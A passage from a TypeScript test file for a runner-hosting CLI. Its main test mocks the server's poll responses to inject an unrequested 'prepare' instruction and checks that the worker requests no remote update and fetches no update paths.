    expect(l.out.join("\n")).toContain("holds 1 runner(s). It is installed when it holds none; none is ended for it.");
    l.stop.abort();
    expect(await run).toBe(EXIT.ok);
  });
});

describe("a worker that does not take the instruction", () => {
  test("placed by hand, it says nothing of taking it; answered with one all the same, it carries on as if nothing was said", async () => {
    const h = createHarness({ pollHoldMs: 20 });
    await selectRepo(h);
    const c = cli(h, new FakeMac());
    await main(["pair"], withCode(c.io, await pairingToken(h)));
    const paths: string[] = [];
    const polls: any[] = [];
    let injected = 0;
    const forward = c.io.fetch!;
    c.io.fetch = async (url, init) => {
      const path = new URL(String(url)).pathname;
      paths.push(path);
      const response = await forward(url, init);
      if (!path.endsWith("/poll")) return response;
      polls.push(JSON.parse(String(init.body)));
      const answer = (await response.clone().json()) as { command: string };
      // What a server that did not look at the report would send.
      if (answer.command !== "none" || injected >= 2) return response;
      injected++;
      return Response.json(instruction("prepare"));
    };
    const done = main(["run"], c.io);
    await until(() => injected === 2);
    await until(async () => (await view(h)).hosts[0]?.offerings.length === 1);
    expect(polls.every((poll) => poll.install?.remoteUpdate === undefined)).toBe(true);
    expect(paths.filter((path) => path.includes("/updates/"))).toEqual([]);
    expect(paths.filter((path) => path.startsWith("/get2knowio/"))).toEqual([]);
    c.stop.abort();
    expect(await done).toBe(EXIT.ok);
    expect(c.output()).not.toContain("update");
  });
});
